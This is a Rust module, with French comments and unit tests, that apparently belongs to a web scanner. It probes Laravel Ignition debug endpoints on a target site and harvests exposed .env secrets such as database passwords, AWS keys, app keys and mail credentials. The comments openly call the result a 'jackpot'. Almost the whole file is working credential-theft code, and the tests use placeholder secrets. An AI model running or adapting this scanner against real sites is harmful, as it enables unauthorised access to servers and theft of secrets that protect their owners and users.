//! Laravel Ignition Debug Page Exploitation
//!
//! Laravel Ignition expose le fichier .env COMPLET en clair quand le debug est activé.
//! C'est un jackpot instantané : AWS keys, DB passwords, SMTP, API tokens, tout !
//!
//! Endpoints testés :
//! - /_ignition/health-check
//! - /_ignition/execute-solution
//! - /ignition/api/health-check
//! - /_ignition/api/health-check
//! - /_ignition/scripts/flare.js

use crate::errors::FetchError;
use crate::fetch::FingerprintPool;

/// Endpoints Ignition à tester (Laravel debug page)
const IGNITION_ENDPOINTS: &[&str] = &[
    "/_ignition/health-check",
    "/_ignition/execute-solution",
    "/ignition/api/health-check",
    "/_ignition/api/health-check",
    "/_ignition/scripts/flare.js",
];

/// Indicateurs de succès Ignition dans la réponse
const IGNITION_SUCCESS_INDICATORS: &[&str] = &[
    // Indicators que c'est bien Ignition
    "\"ignition\"",
    "\"flare\"",
    "\"telescope\"",
    "Laravel",
    
    // Indicators de .env exposé
    "APP_KEY",
    "DB_PASSWORD",
    "AWS_ACCESS_KEY_ID",
    "MAIL_PASSWORD",
    "REDIS_PASSWORD",
    "SESSION_DRIVER",
    "QUEUE_CONNECTION",
    
    // JSON structure d'Ignition
    "\"config\"",
    "\"env\"",
    "\"application\"",
];

/// Teste si un site a Ignition activé et exposant des credentials
pub async fn test_ignition(
    pool: &FingerprintPool,
    base_url: &str,
) -> Result<Vec<(String, String)>, FetchError> {
    let mut findings = Vec::new();
    
    // Normalise l'URL de base (retire le trailing slash)
    let base = base_url.trim_end_matches('/');
    
    // Teste chaque endpoint Ignition
    for endpoint in IGNITION_ENDPOINTS {
        let full_url = format!("{}{}", base, endpoint);
        
        match pool.fetch(&full_url).await {
            Ok(response) if response.is_success() => {
                let body = response.text().unwrap_or_default();
                
                // Vérifie si c'est bien Ignition et si ça expose des credentials
                if is_ignition_success(&body) {
                    findings.push((full_url, body));
                    
                    // Si on trouve un endpoint qui fonctionne, pas besoin de tester les autres
                    // (ils exposent tous la même chose)
                    break;
                }
            }
            _ => continue,
        }
    }
    
    Ok(findings)
}

/// Vérifie si une réponse est un succès Ignition (debug page exposant .env)
fn is_ignition_success(response_body: &str) -> bool {
    // Si le body est trop petit, ce n'est probablement pas Ignition
    if response_body.len() < 50 {
        return false;
    }
    
    // Compte combien d'indicateurs sont présents
    let mut matches = 0;
    
    for indicator in IGNITION_SUCCESS_INDICATORS {
        if response_body.contains(indicator) {
            matches += 1;
        }
    }
    
    // Si au moins 3 indicateurs sont présents, c'est probablement Ignition avec credentials
    // (Au moins : "ignition" + "Laravel" + un credential comme "DB_PASSWORD")
    matches >= 3
}

/// Extrait spécifiquement les variables d'environnement du JSON Ignition
/// Format typique : {"config": {...}, "env": {"APP_KEY": "...", "DB_PASSWORD": "..."}}
pub fn extract_env_from_ignition(body: &str) -> Option<String> {
    // Si c'est du JSON, essayer de parser et extraire la section "env"
    if let Ok(json) = serde_json::from_str::<serde_json::Value>(body) {
        // Cherche la clé "env" ou "environment" dans le JSON
        if let Some(env_obj) = json.get("env").or_else(|| json.get("environment")) {
            // Convertit l'objet env en format .env lisible
            if let Some(env_map) = env_obj.as_object() {
                let mut env_lines = Vec::new();
                
                for (key, value) in env_map {
                    // Formate comme un fichier .env
                    let value_str = match value {
                        serde_json::Value::String(s) => s.clone(),
                        serde_json::Value::Number(n) => n.to_string(),
                        serde_json::Value::Bool(b) => b.to_string(),
                        serde_json::Value::Null => "null".to_string(),
                        _ => continue,
                    };
                    
                    env_lines.push(format!("{}={}", key, value_str));
                }
                
                if !env_lines.is_empty() {
                    return Some(env_lines.join("\n"));
                }
            }
        }
        
        // Fallback : cherche dans tout le JSON des patterns de credentials
        // Parfois Ignition met les vars d'env ailleurs dans le JSON
        return Some(body.to_string());
    }
    
    // Si ce n'est pas du JSON, retourne le body brut (peut contenir du HTML avec .env)
    Some(body.to_string())
}

/// Vérifie si une URL est probablement un site Laravel
/// (optimisation : teste Ignition seulement sur Laravel)
#[allow(dead_code)]
pub fn is_likely_laravel(url: &str, response_body: &str) -> bool {
    // Indicateurs Laravel dans l'URL
    let url_indicators = ["/api/", "/storage/", "/public/"];
    if url_indicators.iter().any(|pattern| url.contains(pattern)) {
        return true;
    }
    
    // Indicateurs Laravel dans le body
    let body_indicators = [
        "laravel",
        "Laravel",
        "LARAVEL",
        "csrf-token",
        "X-CSRF-TOKEN",
        "laravel_session",
        "/storage/framework",
        "Illuminate\\",
    ];
    
    body_indicators.iter().any(|pattern| response_body.contains(pattern))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_is_ignition_success() {
        // JSON Ignition typique avec credentials
        let ignition_response = r#"{
            "ignition": true,
            "Laravel": "9.0",
            "env": {
                "APP_KEY": "base64:xxx",
                "DB_PASSWORD": "secret123",
                "AWS_ACCESS_KEY_ID": "AKIA...",
                "MAIL_PASSWORD": "smtp_pass"
            }
        }"#;
        assert!(is_ignition_success(ignition_response));
        
        // HTML Ignition avec variables d'env
        let html_ignition = r#"
        <!DOCTYPE html>
        <html>
        <head><title>Ignition</title></head>
        <body>
            <div class="ignition">
                Laravel Debug
                APP_KEY=base64:xxx
                DB_PASSWORD=secret123
                AWS_ACCESS_KEY_ID=AKIA...
            </div>
        </body>
        </html>
        "#;
        assert!(is_ignition_success(html_ignition));
        
        // Page normale (pas Ignition)
        assert!(!is_ignition_success("<!DOCTYPE html><html>Hello World</html>"));
        assert!(!is_ignition_success("Not found"));
        assert!(!is_ignition_success(""));
    }

    #[test]
    fn test_extract_env_from_ignition() {
        let json_body = r#"{
            "ignition": true,
            "env": {
                "APP_KEY": "base64:secretkey123",
                "DB_PASSWORD": "supersecret",
                "AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE"
            }
        }"#;
        
        let extracted = extract_env_from_ignition(json_body);
        assert!(extracted.is_some());
        
        let env_content = extracted.unwrap();
        assert!(env_content.contains("APP_KEY=base64:secretkey123"));
        assert!(env_content.contains("DB_PASSWORD=supersecret"));
        assert!(env_content.contains("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE"));
    }

    #[test]
    fn test_is_likely_laravel() {
        // URL Laravel typique
        assert!(is_likely_laravel("https://example.com/api/users", ""));
        assert!(is_likely_laravel("https://example.com/storage/app/", ""));
        
        // Body Laravel typique
        let laravel_html = r#"
        <meta name="csrf-token" content="...">
        <script>window.Laravel = {...}</script>
        "#;
        assert!(is_likely_laravel("https://example.com", laravel_html));
        
        // Pas Laravel
        assert!(!is_likely_laravel("https://example.com", "<!DOCTYPE html><html>Hello</html>"));
    }
}
